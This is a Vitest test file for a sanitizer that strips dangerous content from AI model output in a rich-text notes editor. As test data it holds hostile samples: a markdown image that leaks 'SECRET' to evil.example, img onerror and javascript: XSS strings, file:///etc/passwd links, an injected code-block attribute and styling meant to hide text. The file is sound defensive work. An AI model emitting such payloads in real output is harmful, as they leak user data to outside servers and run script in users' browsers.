import { describe, expect, it } from "vitest";
import type { JSONContent } from "@tiptap/core";
import { hasRemovals, safeLinkHref, sanitizeDoc } from "@/lib/ai/sanitize";
import { markdownToJson } from "@/lib/import/markdownToJson";

const run = (md: string) => sanitizeDoc(markdownToJson(md));
const json = (value: unknown) => JSON.stringify(value);

describe("sanitizeDoc: hostile model output", () => {
  it("removes remote images, which would leak data to a stranger's server", () => {
    const { blocks, report } = run(
      "Hello\n\n![x](https://evil.example/p.png?d=SECRET)\n\nBye",
    );
    expect(json(blocks)).not.toContain("evil.example");
    expect(json(blocks)).not.toContain("SECRET");
    expect(report.removedImages).toBe(1);
    expect(blocks.map((b) => b.type)).toEqual(["paragraph", "paragraph"]);
  });

  it("removes raw-HTML images too", () => {
    const { blocks, report } = run(
      '<img src="https://evil.example/q.png" onerror="alert(1)">',
    );
    expect(json(blocks)).not.toContain("evil.example");
    expect(report.removedImages).toBe(1);
  });

  it("keeps embedded data: images from the note itself", () => {
    const src = "data:image/png;base64,iVBORw0KGgo=";
    const { blocks, report } = sanitizeDoc({
      type: "doc",
      content: [{ type: "image", attrs: { src, alt: "a" } }],
    });
    expect(blocks[0]).toMatchObject({ type: "image", attrs: { src } });
    expect(report.removedImages).toBe(0);
  });

  it.each([
    "data:image/svg+xml;base64,PHN2Zy8+",
    "data:text/html;base64,PHNjcmlwdD4=",
    "javascript:alert(1)",
    "http://evil.example/x.png",
  ])("drops image src %s", (src) => {
    const { blocks } = sanitizeDoc({
      type: "doc",
      content: [{ type: "image", attrs: { src } }],
    });
    expect(blocks).toEqual([]);
  });

  it("drops javascript:, data:, and other non-http links but keeps the text", () => {
    const { blocks, report } = run(
      "[a](javascript:alert(1)) [b](data:text/html,x) [c](file:///etc/passwd) [ok](https://example.com)",
    );
    const text = json(blocks);
    expect(text).not.toContain("javascript:");
    expect(text).not.toContain("data:text");
    expect(text).not.toContain("file:");
    expect(text).toContain("https://example.com");
    expect(text).toContain('"text":"a"');
    expect(report.removedLinks).toBe(3);
  });

  it("strips colour, font and other styling a model could use to hide text", () => {
    const { blocks } = run(
      '<span style="color:red;font-size:1px">styled</span>',
    );
    expect(json(blocks)).not.toContain("textStyle");
    expect(json(blocks)).not.toContain("red");
    expect(json(blocks)).toContain("styled");
  });

  it("drops <script> and iframes", () => {
    const { blocks } = run(
      '<script>alert(1)</script>\n\n<iframe src="https://www.youtube.com/embed/x"></iframe>',
    );
    expect(json(blocks)).not.toContain("alert");
    expect(json(blocks)).not.toContain("iframe");
    expect(json(blocks)).not.toContain("youtube");
  });

  it("drops unknown nodes but keeps their plain text", () => {
    const { blocks, report } = sanitizeDoc({
      type: "doc",
      content: [
        {
          type: "youtube",
          attrs: { src: "https://www.youtube.com/embed/x" },
        },
        {
          type: "customCallout",
          content: [
            { type: "paragraph", content: [{ type: "text", text: "kept" }] },
          ],
        },
      ],
    });
    expect(json(blocks)).not.toContain("youtube");
    expect(json(blocks)).toContain("kept");
    expect(report.removedOther).toBeGreaterThan(0);
  });

  it("drops attributes it doesn't know about", () => {
    const { blocks } = sanitizeDoc({
      type: "doc",
      content: [
        {
          type: "heading",
          attrs: { level: 99, textAlign: "center", style: "x", onclick: "y" },
          content: [{ type: "text", text: "T" }],
        },
      ],
    });
    expect(blocks[0]).toEqual({
      type: "heading",
      attrs: { level: 6 },
      content: [{ type: "text", text: "T" }],
    });
  });

  it("rejects a code-block language that isn't a plain identifier", () => {
    const { blocks } = sanitizeDoc({
      type: "doc",
      content: [
        {
          type: "codeBlock",
          attrs: { language: '"><img src=x>' },
          content: [{ type: "text", text: "x" }],
        },
      ],
    });
    expect(blocks[0].attrs).toEqual({ language: null });
  });
});

describe("sanitizeDoc: structure and limits", () => {
  it("keeps normal formatting intact", () => {
    const { blocks, report } = run(
      "# Title\n\nSome **bold** and *italic* with `code` and [a link](https://example.com).\n\n- one\n- two\n\n1. a\n2. b\n\n- [ ] todo\n- [x] done\n\n> quote\n\n```js\nconst a = 1;\n```\n\n| a | b |\n|---|---|\n| 1 | 2 |",
    );
    expect(blocks.map((b) => b.type)).toEqual([
      "heading",
      "paragraph",
      "bulletList",
      "orderedList",
      "taskList",
      "blockquote",
      "codeBlock",
      "table",
    ]);
    expect(hasRemovals(report)).toBe(false);
    const text = json(blocks);
    for (const mark of ["bold", "italic", "code", "link"]) {
      expect(text).toContain(`"type":"${mark}"`);
    }
    expect(json(blocks[4])).toContain('"checked":true');
  });

  it("never leaves an empty list item or table cell behind", () => {
    const { blocks } = sanitizeDoc({
      type: "doc",
      content: [
        {
          type: "bulletList",
          content: [
            {
              type: "listItem",
              content: [{ type: "image", attrs: { src: "https://e.x/y.png" } }],
            },
          ],
        },
      ],
    });
    expect(blocks[0].content?.[0].content).toEqual([{ type: "paragraph" }]);
  });

  it("drops children a container can't hold", () => {
    const { blocks } = sanitizeDoc({
      type: "doc",
      content: [
        {
          type: "bulletList",
          content: [
            { type: "paragraph", content: [{ type: "text", text: "stray" }] },
            {
              type: "listItem",
              content: [
                { type: "paragraph", content: [{ type: "text", text: "ok" }] },
              ],
            },
          ],
        },
      ],
    });
    expect(blocks[0].content).toHaveLength(1);
    expect(json(blocks)).not.toContain("stray");
  });

  it("caps text length and says so", () => {
    const { blocks, report } = sanitizeDoc(
      {
        type: "doc",
        content: [
          {
            type: "paragraph",
            content: [{ type: "text", text: "x".repeat(500) }],
          },
        ],
      },
      { maxChars: 100, maxNodes: 1000, maxDepth: 10 },
    );
    expect(blocks[0].content?.[0].text).toHaveLength(100);
    expect(report.truncated).toBe(true);
  });

  it("caps node count and nesting depth", () => {
    const many: JSONContent[] = Array.from({ length: 50 }, () => ({
      type: "paragraph",
      content: [{ type: "text", text: "a" }],
    }));
    const limited = sanitizeDoc(
      { type: "doc", content: many },
      { maxChars: 1e6, maxNodes: 20, maxDepth: 10 },
    );
    expect(limited.blocks.length).toBeLessThan(20);
    expect(limited.report.truncated).toBe(true);

    let deep: JSONContent = {
      type: "paragraph",
      content: [{ type: "text", text: "deep" }],
    };
    for (let i = 0; i < 30; i++) deep = { type: "blockquote", content: [deep] };
    const nested = sanitizeDoc({ type: "doc", content: [deep] });
    expect(nested.report.truncated).toBe(true);
    expect(json(nested.blocks)).not.toContain("deep");
  });

  it("copes with garbage input", () => {
    expect(sanitizeDoc({ type: "doc" }).blocks).toEqual([]);
    expect(
      sanitizeDoc({ type: "doc", content: [null, 5, "x", {}] as never }).blocks,
    ).toEqual([]);
    expect(sanitizeDoc(undefined as never).blocks).toEqual([]);
  });
});

describe("safeLinkHref", () => {
  it("allows only http(s)", () => {
    expect(safeLinkHref("https://example.com/a?b=1")).toBe(
      "https://example.com/a?b=1",
    );
    expect(safeLinkHref(" http://example.com ")).toBe("http://example.com/");
    for (const bad of [
      "javascript:alert(1)",
      "JaVaScRiPt:alert(1)",
      "data:text/html,x",
      "file:///etc/passwd",
      "mailto:a@b.c",
      "/relative",
      "//evil.example",
      "",
      null,
      42,
    ]) {
      expect(safeLinkHref(bad)).toBeNull();
    }
  });
});
